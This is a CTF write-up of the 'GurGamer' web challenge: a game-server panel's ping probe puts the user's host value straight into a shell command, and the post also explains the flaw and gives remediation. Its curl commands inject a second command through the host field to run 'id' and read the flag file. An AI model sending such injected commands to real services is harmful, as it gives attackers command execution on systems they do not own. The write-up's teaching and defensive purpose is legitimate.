---
title: "HackTheWeb CTF 2026: GurGamer (Web, Command Injection)"
description: "A network probe that concatenates the host into a shell command."
date: 2026-12-10 16:10:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, command-injection, rce]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / OS command injection |
| **Difficulty** | Easy (100 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{24b6c4f21d1ee81208ddc3eab5136100}` |
| **Solved By** | **0xR3v3ng3r** |

---

![GurGamer: overview](/assets/img/posts/hacktheweb/hacktheweb-gurgamer-01-brief.svg){: .shadow .rounded-10 }


### OS command injection in a network "probe"

**Overview.** GurGamer is a game-server hosting panel. Each server has a "Network" tab with a "Server Query" tool that checks whether a host is reachable from the platform nodes. Briefing: *"look closely at how the probe runs its check against whatever host you hand it."*

**Reconnaissance.** The form (`id="probe-form"`, field `host`) is driven by JavaScript. Testing the likely endpoints, I find **`/api/probe`**:

```bash
curl -s -X POST "$BASE/api/probe" --data "host=127.0.0.1"
# {"ok":false,"command":"ping -c 1 -W 2 127.0.0.1","output":"ping: ..."}
```

**Vulnerability analysis.** The JSON response **exposes the executed command**: `ping -c 1 -W 2 <host>`. The supplied host is concatenated into a shell command line with no validation or escaping, which gives **OS command injection**. I chain a second command with `;`.

**Exploitation.**

```bash
curl -s -X POST "$BASE/api/probe" --data-urlencode "host=127.0.0.1; id; cat /flag* 2>&1"
# "output":"uid=1100(gurgamer) ... \nWEBVERSE{...}\nping: ..."
```

**Exploit.** The code above is the full exploit for this challenge (Python standard library only, in the master exploit).

**Flag:** `WEBVERSE{24b6c4f21d1ee81208ddc3eab5136100}`

**The logic behind the flaw.** The code passes user input to a **shell**, typically `os.system("ping -c 1 -W 2 " + host)` or `shell=True` in Python. The shell then interprets the metacharacters (`;`, `|`, `$()`, `&&`), so `host` is no longer an argument but a piece of script. This is the same root cause as every injection: data is evaluated as code by a subsystem (here the command interpreter). Returning the raw command and its output in the response makes the information leak even worse.

**Remediation.** Do not invoke a shell. Run the binary directly with an **argument array** (`subprocess.run(["ping","-c","1","-W","2",host], shell=False)`), so `host` stays a single, uninterpreted argument. Additionally validate `host` against an **allowlist** (a strict IPv4/IPv6 or domain-name regex), limit its length, and ideally resolve/check the target to prevent SSRF as well. Never return the command or the raw output to the client: return a simple "reachable / unreachable" boolean. Run the service with least privilege, in an environment with no sensitive file accessible.


![GurGamer: exploit run](/assets/img/posts/hacktheweb/hacktheweb-gurgamer-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **0xR3v3ng3r***
